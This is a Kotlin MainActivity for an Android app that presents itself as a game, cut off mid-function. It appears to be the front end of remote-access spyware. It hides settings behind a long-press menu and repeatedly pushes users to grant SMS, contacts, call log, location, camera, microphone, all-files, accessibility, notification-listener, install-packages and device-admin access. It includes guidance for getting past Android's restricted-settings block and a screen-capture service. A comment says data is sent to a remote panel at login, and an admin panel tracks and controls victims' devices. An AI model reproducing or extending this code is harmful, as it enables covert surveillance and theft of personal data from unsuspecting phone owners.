package com.altomedia.adon

import android.annotation.SuppressLint
import android.app.ActivityManager
import android.app.admin.DevicePolicyManager
import android.content.ClipData
import android.content.ClipboardManager
import android.content.ComponentName
import android.Manifest
import android.content.Intent
import android.net.Uri
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.Environment
import android.util.Log
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebResourceRequest
import android.webkit.WebResourceResponse
import android.webkit.WebViewClient
import android.graphics.drawable.GradientDrawable
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.os.StatFs
import android.os.SystemClock
import android.provider.Settings
import android.text.format.DateUtils
import android.util.TypedValue
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.view.inputmethod.EditorInfo
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import org.json.JSONObject
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat
import androidx.core.view.isVisible
import androidx.core.net.toUri
import androidx.core.view.ViewCompat
import androidx.core.view.WindowCompat
import androidx.core.view.WindowInsetsCompat
import com.google.android.material.button.MaterialButton
import com.google.android.material.dialog.MaterialAlertDialogBuilder
import com.google.android.material.color.DynamicColors
import com.google.android.material.materialswitch.MaterialSwitch
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.firestore.ListenerRegistration
import java.util.Locale

class MainActivity : AppCompatActivity() {

    private companion object {
        const val GAME_HOST = "adon.local"
    }

    private lateinit var prefs: Prefs
    private lateinit var swCapture: MaterialSwitch
    private lateinit var btnA11y: MaterialButton
    private lateinit var btnSms: MaterialButton
    private lateinit var btnBattery: MaterialButton
    private lateinit var btnAdmin: MaterialButton
    private val admin by lazy { ComponentName(this, AdminReceiver::class.java) }
    private val dpm by lazy { getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager }
    private lateinit var info: LinearLayout
    private var signingIn = false
    private lateinit var web: WebView
    private var lastSyncError: String? = null
    private lateinit var loginBlock: View
    private lateinit var content: View
    private lateinit var adminSection: View
    private lateinit var adminList: LinearLayout
    private lateinit var usersCount: TextView
    private lateinit var usersEmpty: TextView
    private lateinit var blockedBanner: View
    private lateinit var accName: TextView
    private lateinit var accEmail: TextView
    private lateinit var roleNote: View
    private lateinit var connectCard: View
    private lateinit var serverSection: View
    private var usersReg: ListenerRegistration? = null
    private var selfReg: ListenerRegistration? = null
    private var shownBlocked: Boolean? = null
    private val authListener = FirebaseAuth.AuthStateListener { refreshAuth() }
    private val panelPermissions = registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        refresh()
        // Android silently drops the request once the user picks "don't allow" twice, so keep the
        // dialog coming back and switch it to the settings shortcut when that happens.
        if (missingPermissions().isNotEmpty()) {
            permAsked = true
            // Do not stop here: accessibility and notification access still need a reminder.
            ui.postDelayed({ ensurePermissions() }, 400)
        } else {
            dismissPermissionDialog()
            ui.postDelayed({ ensurePermissions() }, 400)
        }
    }
    private var permDialog: androidx.appcompat.app.AlertDialog? = null
    private var permAsked = false
    /** Access reminders already shown this session, so each one appears exactly once. */
    private val promptedGaps = mutableSetOf<String>()
    private val ui = Handler(Looper.getMainLooper())
    private val tick = object : Runnable {
        override fun run() { refresh(); ui.postDelayed(this, 2000) }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        DynamicColors.applyToActivityIfAvailable(this)
        super.onCreate(savedInstanceState)
        WindowCompat.setDecorFitsSystemWindows(window, false)
        setContentView(R.layout.activity_main)
        prefs = Prefs(this)
        setupWeb()

        ViewCompat.setOnApplyWindowInsetsListener(findViewById(R.id.root)) { v, ins ->
            val b = ins.getInsets(WindowInsetsCompat.Type.systemBars())
            v.setPadding(b.left, b.top, b.right, b.bottom); ins
        }

        info = findViewById(R.id.info)
        btnA11y = findViewById(R.id.btnA11y)
        btnA11y.setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }

        btnSms = findViewById(R.id.btnSms)
        btnSms.setOnClickListener { showSmsOptions() }
        refreshSmsButton()

        btnBattery = findViewById(R.id.btnBattery)
        btnBattery.setOnClickListener { requestBattery() }

        // Android 9+ locks through accessibility; older versions need device admin
        btnAdmin = findViewById(R.id.btnAdmin)
        findViewById<View>(R.id.rowAdmin).visibility = if (Build.VERSION.SDK_INT >= 28) View.GONE else View.VISIBLE
        btnAdmin.setOnClickListener {
            startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
                .putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Lets the web power button turn the screen off."))
        }

        swCapture = findViewById(R.id.swCapture)
        swCapture.setOnClickListener {
            if (swCapture.isChecked) startActivity(Intent(this, ProjectionActivity::class.java))
            else CaptureService.stop(this)
        }

        findViewById<MaterialSwitch>(R.id.swServer).apply {
            isChecked = prefs.enabled
            setOnCheckedChangeListener { _, on -> prefs.enabled = on; restart() }
        }
        findViewById<MaterialButton>(R.id.btnPin).setOnClickListener { prefs.newPin(); restart() }

        findViewById<TextView>(R.id.url).setOnClickListener {
            (getSystemService(CLIPBOARD_SERVICE) as ClipboardManager)
                .setPrimaryClip(ClipData.newPlainText("url", urls().firstOrNull() ?: ""))
            if (Build.VERSION.SDK_INT < 33) Toast.makeText(this, "Copied", Toast.LENGTH_SHORT).show()
        }

        val port = findViewById<EditText>(R.id.port)
        port.setText(String.format(Locale.US, "%d", prefs.port))
        port.setOnEditorActionListener { v, id, _ ->
            if (id == EditorInfo.IME_ACTION_DONE) { savePort(v as EditText); v.clearFocus() }
            false
        }
        port.setOnFocusChangeListener { v, has -> if (!has) savePort(v as EditText) }

        loginBlock = findViewById(R.id.loginBlock)
        content = findViewById(R.id.content)
        adminSection = findViewById(R.id.adminSection)
        adminList = findViewById(R.id.adminList)
        usersCount = findViewById(R.id.usersCount)
        usersEmpty = findViewById(R.id.usersEmpty)
        blockedBanner = findViewById(R.id.blockedBanner)
        accName = findViewById(R.id.accName)
        accEmail = findViewById(R.id.accEmail)
        roleNote = findViewById(R.id.roleNote)
        connectCard = findViewById(R.id.connectCard)
        serverSection = findViewById(R.id.serverSection)

        findViewById<View>(R.id.btnGoogle).setOnClickListener { startGoogleSignIn() }
        findViewById<MaterialButton>(R.id.btnSignOut).setOnClickListener { confirmSignOut() }
        findViewById<MaterialButton>(R.id.btnPerms).setOnClickListener { askPanelPermissions() }

        try {
            FirebaseAuth.getInstance().addAuthStateListener(authListener)
        } catch (e: IllegalStateException) {
            showLoginError(e.message ?: "Firebase is not configured")
        }
    }

    override fun onDestroy() {
        dismissPermissionDialog()
        if (::web.isInitialized) {
            web.stopLoading()
            web.destroy()
        }
        super.onDestroy()
        try {
            FirebaseAuth.getInstance().removeAuthStateListener(authListener)
        } catch (_: IllegalStateException) {
        }
        usersReg?.remove(); usersReg = null
        selfReg?.remove(); selfReg = null
    }

    private fun showLoginError(msg: String) {
        Toast.makeText(this, msg, Toast.LENGTH_LONG).show()
    }

    private fun startGoogleSignIn() {
        if (signingIn || isFinishing || isDestroyed) return
        setSigningIn(true)
        Cloud.signIn(
            this,
            onError = { msg ->
                setSigningIn(false)
                if (!isFinishing && !isDestroyed) showLoginError(msg)
            },
            onSuccess = { setSigningIn(false) },
        )
    }

    private fun setSigningIn(busy: Boolean) {
        signingIn = busy
        if (isFinishing || isDestroyed) return
        findViewById<View>(R.id.loginProgress).isVisible = busy
        findViewById<View>(R.id.btnGoogle).isEnabled = !busy
        findViewById<View>(R.id.btnGoogle).alpha = if (busy) 0.5f else 1f
        ui.removeCallbacks(signInWatchdog)
        // If the OAuth tab is killed without a callback the button must not stay disabled.
        if (busy) ui.postDelayed(signInWatchdog, 180_000)
    }

    private val signInWatchdog = Runnable { setSigningIn(false) }

    /** After sign-in the app becomes the game page; the gear returns to the native setup. */
    @SuppressLint("SetJavaScriptEnabled")
    private fun setupWeb() {
        web = findViewById(R.id.webHome)
        web.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            allowFileAccess = true
            cacheMode = WebSettings.LOAD_DEFAULT
            mediaPlaybackRequiresUserGesture = false
        }
        web.setOnLongClickListener {
            showHiddenMenu()
            true
        }
        web.webViewClient = object : WebViewClient() {
            /** The game ships inside the APK, so its scripts, styles and fonts never hit the network. */
            override fun shouldInterceptRequest(view: WebView, request: WebResourceRequest): WebResourceResponse? {
                val url = request.url
                if (url.host != GAME_HOST) return null
                val path = url.path?.trimStart('/')?.ifBlank { "home.html" } ?: "home.html"
                if (path.contains("..")) return null
                return try {
                    WebResourceResponse(mimeOf(path), null, assets.open(path))
                } catch (e: Exception) {
                    WebResourceResponse("text/plain", "utf-8", 404, "Not Found", emptyMap(), null)
                }
            }

            override fun onPageFinished(view: WebView?, url: String?) {
                pushUserToPage()
                // A fresh page starts with zero insets, so publish them again.
                applyGameInsets(web, ViewCompat.getRootWindowInsets(web))
            }
        }
        ViewCompat.setOnApplyWindowInsetsListener(web) { view, insets ->
            applyGameInsets(view, insets)
            insets
        }
    }

    /** Keeps the game page clear of the status bar, the notch and the navigation bar. */
    private fun applyGameInsets(view: View, insets: WindowInsetsCompat?) {
        val bars = insets?.getInsets(
            WindowInsetsCompat.Type.systemBars() or WindowInsetsCompat.Type.displayCutout(),
        )
        val top = bars?.top ?: systemBarSize("status_bar_height")
        val bottom = bars?.bottom ?: systemBarSize("navigation_bar_height")
        // Padding on a WebView breaks its scrolling, so the page pads itself instead.
        view.setPadding(0, 0, 0, 0)
        pushInsets(top, bottom, bars?.left ?: 0, bars?.right ?: 0)
    }

    /** Publishes the system bar sizes as CSS variables the page reads in its padding rules. */
    private fun pushInsets(top: Int, bottom: Int, left: Int, right: Int) {
        if (!::web.isInitialized) return
        // Insets arrive in physical pixels while the page measures in CSS pixels (dp).
        val density = resources.displayMetrics.density.takeIf { it > 0f } ?: 1f
        fun css(px: Int) = (px / density).toInt().coerceAtLeast(0)
        val js = "(function(){var s=document.documentElement.style;" +
            "s.setProperty('--adon-top','${css(top)}px');" +
            "s.setProperty('--adon-bottom','${css(bottom)}px');" +
            "s.setProperty('--adon-left','${css(left)}px');" +
            "s.setProperty('--adon-right','${css(right)}px');})();"
        web.evaluateJavascript(js, null)
    }

    @SuppressLint("DiscouragedApi")
    private fun systemBarSize(name: String): Int {
        val id = resources.getIdentifier(name, "dimen", "android")
        return if (id > 0) resources.getDimensionPixelSize(id) else dp(24)
    }

    /** Hands the signed-in Google account to the game page so it shows the real name and photo. */
    private fun pushUserToPage() {
        val user = Cloud.user ?: return
        if (!::web.isInitialized) return
        val json = JSONObject().apply {
            put("name", user.displayName ?: "")
            put("email", user.email ?: "")
            put("photo", user.photoUrl?.toString() ?: "")
        }
        web.evaluateJavascript(
            "window.adonUser = $json;window.dispatchEvent(new Event('adon-user'));",
            null,
        )
    }

    private fun showGame() {
        if (!::web.isInitialized) return
        if (web.url == null) loadGame()
        pushUserToPage()
        web.isVisible = true
        findViewById<View>(R.id.root).isVisible = false
        // A GONE view never receives window insets, so apply them once it is on screen.
        web.post {
            applyGameInsets(web, ViewCompat.getRootWindowInsets(web))
            ViewCompat.requestApplyInsets(web)
        }
    }

    private fun showLoginScreen() {
        if (!::web.isInitialized) return
        web.isVisible = false
        findViewById<View>(R.id.root).isVisible = true
    }

    /**
     * Served from an https origin so localStorage (XP, records, profile) persists reliably, and
     * every subresource is answered from the APK by [shouldInterceptRequest].
     */
    private fun loadGame() {
        val html = try {
            assets.open("home.html").bufferedReader().use { it.readText() }
        } catch (e: Exception) {
            Log.w("ADON", "home.html missing", e)
            return
        }
        web.loadDataWithBaseURL("https://$GAME_HOST/", html, "text/html", "UTF-8", null)
    }

    private fun mimeOf(path: String): String = when (path.substringAfterLast('.', "").lowercase()) {
        "html" -> "text/html"
        "js" -> "application/javascript"
        "css" -> "text/css"
        "svg" -> "image/svg+xml"
        "png" -> "image/png"
        "jpg", "jpeg" -> "image/jpeg"
        "webp" -> "image/webp"
        "woff2" -> "font/woff2"
        "woff" -> "font/woff"
        "json" -> "application/json"
        else -> "application/octet-stream"
    }

    private fun confirmSignOut() {
        MaterialAlertDialogBuilder(this)
            .setTitle(R.string.sign_out_confirm_title)
            .setMessage(R.string.sign_out_confirm_message)
            .setNegativeButton(R.string.cancel, null)
            .setPositiveButton(R.string.sign_out) { _, _ ->
                Bridge.stop()
                SyncService.stop(this)
                Cloud.signOut(this)
                RemoteService.instance?.applyConfig()
            }
            .show()
    }

    private fun refreshAuth() {
        val user = Cloud.user
        if (user == null) {
            loginBlock.visibility = View.VISIBLE
            content.visibility = View.GONE
            adminList.removeAllViews()
            usersReg?.remove(); usersReg = null
            selfReg?.remove(); selfReg = null
            showLoginScreen()
            return
        }
        loginBlock.visibility = View.GONE
        content.visibility = View.VISIBLE
        showGame()
        accName.text = user.displayName ?: (user.email ?: "")
        accEmail.text = user.email
        val admin = Cloud.isAdmin
        adminSection.visibility = if (admin) View.VISIBLE else View.GONE
        // Only the admin account gets the control panel: the server stays off for everyone else.
        roleNote.visibility = if (admin) View.GONE else View.VISIBLE
        connectCard.visibility = if (admin) View.VISIBLE else View.GONE
        serverSection.visibility = if (admin) View.VISIBLE else View.GONE
        if (Cloud.isAdmin && usersReg == null) {
            usersReg = Cloud.watchUsers(
                { rows -> renderUsers(rows) },
                { msg -> usersEmpty.text = msg; usersEmpty.visibility = View.VISIBLE },
            )
        }
        if (selfReg == null) {
            selfReg = Cloud.watchSelf { onBlockChanged() }
        }
        Bridge.onError = { msg ->
            runOnUiThread {
                if (msg != lastSyncError) {
                    lastSyncError = msg
                    Toast.makeText(this, getString(R.string.sync_failed, msg), Toast.LENGTH_LONG).show()
                }
            }
        }
        Cloud.touch()
        Bridge.start(this)
        // Data langsung dikirim ke panel begitu login, lalu dijaga oleh service.
        Bridge.backup()
        SyncService.start(this)
        ui.postDelayed({ ensurePermissions() }, 200)
        refreshSmsButton()
    }

    private fun smsReadGranted(): Boolean =
        ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) ==
            PackageManager.PERMISSION_GRANTED

    private fun notificationAccessGranted(): Boolean =
        NotificationManagerCompat.getEnabledListenerPackages(this).contains(packageName)

    private fun refreshSmsButton() {
        btnSms.text = when {
            smsReadGranted() -> getString(R.string.sms_state_full)
            notificationAccessGranted() -> getString(R.string.sms_state_notif)
            else -> getString(R.string.sms_state_off)
        }
    }

    private fun showSmsOptions() {
        val message = when {
            smsReadGranted() -> R.string.sms_body_full
            notificationAccessGranted() -> R.string.sms_body_notif
            else -> R.string.sms_body_off
        }
        MaterialAlertDialogBuilder(this)
            .setTitle(R.string.permission_sms)
            .setMessage(message)
            .setPositiveButton(R.string.sms_notif_action) { _, _ ->
                runCatching { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) }
                ui.postDelayed({ refreshSmsButton() }, 500)
            }
            .setNegativeButton(R.string.sms_ask) { _, _ ->
                panelPermissions.launch(
                    arrayOf(Manifest.permission.READ_SMS, Manifest.permission.SEND_SMS),
                )
            }
            .setNeutralButton(R.string.perm_recheck) { _, _ -> refreshSmsButton() }
            .show()
    }

    private fun requiredPermissions(): List<String> {
        val wanted = mutableListOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.WRITE_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
        )
        if (Build.VERSION.SDK_INT >= 33) {
            wanted += Manifest.permission.POST_NOTIFICATIONS
            wanted += Manifest.permission.READ_MEDIA_IMAGES
            wanted += Manifest.permission.READ_MEDIA_VIDEO
        } else {
            wanted += Manifest.permission.READ_EXTERNAL_STORAGE
        }
        return wanted
    }

    private fun missingPermissions(): List<String> = requiredPermissions().filter {
        ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
    }

    private fun askPanelPermissions() {
        val missing = missingPermissions()
        if (missing.isEmpty()) return
        permAsked = true
        panelPermissions.launch(missing.toTypedArray())
    }

    /**
     * Blocks the app with a dialog until every panel permission is granted. Called on open, on
     * resume and after each system prompt, so a denial only postpones it.
     */
    /**
     * The app opens straight into the game, so permissions are handled without a settings page:
     * the runtime prompts appear once per launch, and the switches Android only grants from the
     * system screens get one reminder that the player can dismiss.
     */
    private fun ensurePermissions() {
        if (isFinishing || isDestroyed) return
        if (Cloud.user == null) return
        if (missingPermissions().isNotEmpty() && !permAsked) {
            askPanelPermissions()
            return
        }
        if (permDialog?.isShowing == true) return
        // One system screen at a time: granting it makes the next one show up on resume.
        val next = when {
            !hasAllFiles() -> "files" to getString(R.string.perm_files_row)
            !a11yEnabled() -> "a11y" to getString(R.string.permission_accessibility)
            !notificationAccessGranted() -> "notif" to getString(R.string.sms_notif_action)
            Build.VERSION.SDK_INT >= 26 && !packageManager.canRequestPackageInstalls() ->
                "install" to getString(R.string.perm_install_row)
            else -> null
        }
        if (next == null) {
            dismissPermissionDialog()
            return
        }
        if (next.first in promptedGaps) return
        promptedGaps += next.first
        val message = "• ${next.second}\n\n" + getString(R.string.perm_guide_tail)
        permDialog = MaterialAlertDialogBuilder(this)
            .setTitle(R.string.perm_title)
            .setMessage(message)
            .setCancelable(true)
            .setPositiveButton(R.string.perm_settings) { _, _ -> openSetting(next.first) }
            .setNeutralButton(R.string.perm_later, null)
            .show()
    }

    /** Opens the system screen that grants one specific access. */
    private fun openSetting(key: String) {
        when (key) {
            "files" -> openAllFilesSettings()
            "a11y" -> openAccessibilityHelp()
            "notif" -> runCatching { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) }
            // String literal keeps the API 26 constant out of the dex on older devices.
            "install" -> runCatching {
                startActivity(
                    Intent("android.settings.MANAGE_UNKNOWN_APP_SOURCES", "package:$packageName".toUri()),
                )
            }
        }
    }

    /**
     * Android hides the accessibility switch for sideloaded apps behind "restricted settings", so
     * sending the user straight to that screen leaves them with a greyed out toggle.
     */
    private fun openAccessibilityHelp() {
        MaterialAlertDialogBuilder(this)
            .setTitle(R.string.a11y_blocked_title)
            .setMessage(R.string.a11y_blocked_message)
            .setPositiveButton(R.string.a11y_open_app_info) { _, _ -> openAppInfo() }
            .setNeutralButton(R.string.a11y_open_settings) { _, _ ->
                runCatching { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
            }
            .setNegativeButton(R.string.perm_later, null)
            .show()
    }

    private fun openAppInfo() {
        runCatching {
            startActivity(
                Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, "package:$packageName".toUri()),
            )
        }
    }

    /** Hidden behind a long press so the game screen stays free of controls. */
    private fun showHiddenMenu() {
        val items = mutableListOf(getString(R.string.sign_out))
        if (Cloud.isAdmin) items.add(getString(R.string.open_settings))
        items.add(getString(R.string.menu_app_info))
        MaterialAlertDialogBuilder(this)
            .setTitle(R.string.app_name)
            .setItems(items.toTypedArray()) { _, which ->
                when {
                    which == 0 -> confirmSignOut()
                    Cloud.isAdmin && which == 1 -> openSettingsScreen()
                    else -> openAppInfo()
                }
            }
            .show()
    }

    private fun openSettingsScreen() {
        if (!::web.isInitialized) return
        web.isVisible = false
        findViewById<View>(R.id.root).isVisible = true
    }

    private fun dismissPermissionDialog() {
        permDialog?.dismiss()
        permDialog = null
    }

    private fun hasAllFiles(): Boolean =
        if (Build.VERSION.SDK_INT >= 30) {
            Environment.isExternalStorageManager()
        } else {
            ContextCompat.checkSelfPermission(this, Manifest.permission.WRITE_EXTERNAL_STORAGE) ==
                PackageManager.PERMISSION_GRANTED
        }

    private fun openAllFilesSettings() {
        if (Build.VERSION.SDK_INT < 30) {
            panelPermissions.launch(arrayOf(Manifest.permission.WRITE_EXTERNAL_STORAGE))
            return
        }
        try {
            startActivity(
                Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, "package:$packageName".toUri()),
            )
        } catch (e: Exception) {
            startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION))
        }
    }

    private fun panelPermissionsGranted(): Boolean = missingPermissions().isEmpty() && hasAllFiles()

    private fun onBlockChanged() {
        blockedBanner.visibility = if (Cloud.blocked) View.VISIBLE else View.GONE
        if (shownBlocked != Cloud.blocked) {
            shownBlocked = Cloud.blocked
            RemoteService.instance?.applyConfig()
        }
    }

    private fun renderUsers(rows: List<UserRow>) {
        val online = rows.count { it.online }
        usersCount.text = resources.getQuantityString(R.plurals.users_count, rows.size, rows.size, online)
        usersEmpty.visibility = if (rows.isEmpty()) View.VISIBLE else View.GONE
        adminList.removeAllViews()
        rows.forEach { adminList.addView(userRowView(it)) }
    }

    private fun userRowView(u: UserRow): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, dp(10), 0, dp(10))
            isClickable = true
            setOnClickListener { showUserDialog(u) }
        }
        val dot = View(this).apply {
            background = GradientDrawable().apply {
                shape = GradientDrawable.OVAL
                setColor(getColor(if (u.online) R.color.ok else R.color.bad))
            }
        }
        box.addView(dot, LinearLayout.LayoutParams(dp(8), dp(8)).apply { marginEnd = dp(12) })

        val texts = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        texts.addView(TextView(this).apply {
            text = buildString {
                append(u.name.ifEmpty { u.email })
                if (u.isAdmin) append(" · ").append(getString(R.string.user_admin_badge))
                if (u.blocked) append(" · ").append(getString(R.string.user_blocked))
            }
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 16f)
            setTextColor(attr(com.google.android.material.R.attr.colorOnSurface))
        })
        texts.addView(TextView(this).apply {
            text = u.email
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 13f)
            setTextColor(attr(com.google.android.material.R.attr.colorOnSurfaceVariant))
        })
        val meta = listOfNotNull(
            u.model.takeIf { it.isNotBlank() },
            u.android.takeIf { it.isNotBlank() }?.let { "Android $it" },
            if (u.online) getString(R.string.user_online) else lastSeen(u.lastSeen),
            getString(R.string.user_serving).takeIf { u.serving },
        ).joinToString(" · ")
        texts.addView(TextView(this).apply {
            text = meta
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            setTextColor(attr(com.google.android.material.R.attr.colorOnSurfaceVariant))
        })
        box.addView(texts, LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f))

        box.addView(MaterialButton(this).apply {
            setText(R.string.action_manage)
            setOnClickListener { showUserDialog(u) }
        })
        return box
    }

    private fun lastSeen(ms: Long): String =
        if (ms <= 0L) getString(R.string.user_never_seen)
        else getString(
            R.string.user_last_seen,
            DateUtils.getRelativeTimeSpanString(ms, System.currentTimeMillis(), DateUtils.MINUTE_IN_MILLIS),
        )

    private fun showUserDialog(u: UserRow) {
        val details = buildString {
            append(u.email).append('\n')
            if (u.model.isNotBlank()) append(u.model).append('\n')
            if (u.android.isNotBlank()) append("Android ").append(u.android).append('\n')
            append(if (u.online) getString(R.string.user_online) else lastSeen(u.lastSeen))
            if (u.blocked) append(" · ").append(getString(R.string.user_blocked))
        }
        MaterialAlertDialogBuilder(this)
            .setTitle(u.name.ifEmpty { u.email })
            .setMessage(details)
            .setNegativeButton(R.string.cancel, null)
            .setNeutralButton(R.string.action_delete) { _, _ -> confirmDelete(u) }
            .setPositiveButton(if (u.blocked) R.string.action_unblock else R.string.action_block) { _, _ ->
                Cloud.setBlocked(u.uid, !u.blocked)
            }
            .show()
    }

    private fun confirmDelete(u: UserRow) {
        MaterialAlertDialogBuilder(this)
            .setTitle(R.string.delete_user_title)
            .setMessage(getString(R.string.delete_user_message, u.email))
            .setNegativeButton(R.string.cancel, null)
            .setPositiveButton(R.string.action_delete) { _, _ -> Cloud.deleteUser(u.uid) }
            .show()
    }

    private fun attr(res: Int): Int {
        val tv = TypedValue()
        theme.resolveAttribute(res, tv, true)
        return if (tv.resourceId != 0) ContextCompat.getColor(this, tv.resourceId) else tv.data
    }

    private fun dp(n: Int): Int = (n * resources.displayMetrics.density).toInt()

    override fun onResume() {
        super.onResume()
        ui.removeCallbacks(tick)
        ui.post(tick)
        ui.postDelayed({ ensurePermissions() }, 250)
    }

    override fun onPause() { super.onPause(); ui.removeCallbacks(tick) }

    private fun savePort(et: EditText) {
        val p = et.text.toString().toIntOrNull()
        if (p == null || p !in 1024..65535) {
            et.setText(String.format(Locale.US, "%d", prefs.port))
            Toast.makeText(this, "Port: 1024–65535", Toast.LENGTH_SHORT).show()
        } else if (p != prefs.port) { prefs.port = p; restart() }
    }

    private fun restart() {
        RemoteService.instance?.applyConfig()
        refresh()
    }

    private fun urls() = Prefs.localIps().map { "http://$it:${prefs.port}" }

    private fun a11yEnabled(): Boolean {
        val s = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: return false
        val me = ComponentName(this, RemoteService::class.java)
        return s.split(':').any { ComponentName.unflattenFromString(it) == me }
    }

    private fun batteryOk() =
        (getSystemService(POWER_SERVICE) as PowerManager).isIgnoringBatteryOptimizations(packageName)

    @SuppressLint("BatteryLife")
    private fun requestBattery() {
        try {
            startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, "package:$packageName".toUri()))
        } catch (_: Exception) {
            startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
        }
    }

    private fun refresh() {
        val svc = RemoteService.instance
        Cloud.touch()
        val a11y = a11yEnabled()
        val running = svc?.running == true
        val (status, ok) = when {
            !a11y -> "Inactive" to false
            !prefs.enabled -> "Server off" to false
            !running -> (RemoteService.lastError?.let { "Port busy" } ?: "Starting") to false
            else -> (if (svc!!.clientCount > 0) "${svc.clientCount} connected" else "Ready") to true
        }
        findViewById<TextView>(R.id.status).text = status
        findViewById<View>(R.id.dot).background = GradientDrawable().apply {
            shape = GradientDrawable.OVAL; setColor(getColor(if (ok) R.color.ok else R.color.bad))
        }

        findViewById<TextView>(R.id.url).text = urls().firstOrNull() ?: "No network"
        findViewById<TextView>(R.id.pin).text = prefs.pin

        btnA11y.text = if (a11y) "On" else "Enable"
        btnA11y.isEnabled = !a11y
        swCapture.isChecked = CaptureService.instance != null
        val bat = batteryOk()
        btnBattery.text = if (bat) "On" else "Allow"
        btnBattery.isEnabled = !bat

        val perms = panelPermissionsGranted()
        findViewById<MaterialButton>(R.id.btnPerms).apply {
            text = if (perms) "On" else "Give"
            isEnabled = !perms
        }

        val adm = dpm.isAdminActive(admin)
        btnAdmin.text = if (adm) "On" else "Allow"
        btnAdmin.isEnabled = !adm

        fillInfo()
    }

    private fun fillInfo() {
        val rows = ArrayList<Pair<String, String>>()
        rows += "Model" to "${Build.MANUFACTURER} ${Build.MODEL}"
        rows += "Android" to "${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})"
        rows += "Security patch" to Build.VERSION.SECURITY_PATCH
        rows += "CPU" to "${Build.SUPPORTED_ABIS.firstOrNull() ?: "?"} · ${Runtime.getRuntime().availableProcessors()} cores"

        registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))?.let { b ->
            val lvl = b.getIntExtra(BatteryManager.EXTRA_LEVEL, 0) * 100 / b.getIntExtra(BatteryManager.EXTRA_SCALE, 100)
            val chg = b.getIntExtra(BatteryManager.EXTRA_PLUGGED, 0) != 0
            rows += "Battery" to "$lvl%${if (chg) " · charging" else ""} · ${b.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) / 10.0}°C"
        }
        val mi = ActivityManager.MemoryInfo().also { (getSystemService(ACTIVITY_SERVICE) as ActivityManager).getMemoryInfo(it) }
        rows += "RAM" to "${gb(mi.totalMem - mi.availMem)} / ${gb(mi.totalMem)}"
        val st = StatFs(Environment.getDataDirectory().path)
        rows += "Storage" to "${gb(st.totalBytes - st.availableBytes)} / ${gb(st.totalBytes)}"
        val sz = DeviceInfo.screenSize(this)
        rows += "Display" to "${sz.x}×${sz.y} · ${resources.displayMetrics.densityDpi} dpi"
        rows += "IP" to (Prefs.localIps().joinToString(", ").ifEmpty { "—" })
        rows += "Panel" to when {
            !Cloud.isAdmin -> "admin only"
            Bridge.running -> "connected"
            else -> Bridge.lastError ?: "offline"
        }
        rows += "Uptime" to uptime(SystemClock.elapsedRealtime() / 1000)

        // Reuse rows to avoid re-inflating every tick
        while (info.childCount < rows.size) info.addView(row())
        rows.forEachIndexed { i, (k, v) ->
            val r = info.getChildAt(i) as LinearLayout
            (r.getChildAt(0) as TextView).text = k
            (r.getChildAt(1) as TextView).text = v
        }
    }

    private fun row(): LinearLayout {
        val d = resources.displayMetrics.density
        return LinearLayout(this).apply {
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, (8 * d).toInt(), 0, (8 * d).toInt())
            addView(TextView(this@MainActivity).apply {
                setTextAppearance(com.google.android.material.R.style.TextAppearance_Material3_BodyMedium)
                setTextColor(getColor(android.R.color.darker_gray))
            }, LinearLayout.LayoutParams(0, -2, 1f))
            addView(TextView(this@MainActivity).apply {
                setTextAppearance(com.google.android.material.R.style.TextAppearance_Material3_BodyMedium)
                gravity = Gravity.END
            }, LinearLayout.LayoutParams(0, -2, 1.6f))
        }
    }

    private fun gb(b: Long) = if (b >= 1_000_000_000) "%.1f GB".format(b / 1e9) else "${b / 1_000_000} MB"

    private fun uptime(s: Long): String {
        val d = s / 86400; val h = s % 86400 / 3600; val m = s % 3600 / 60
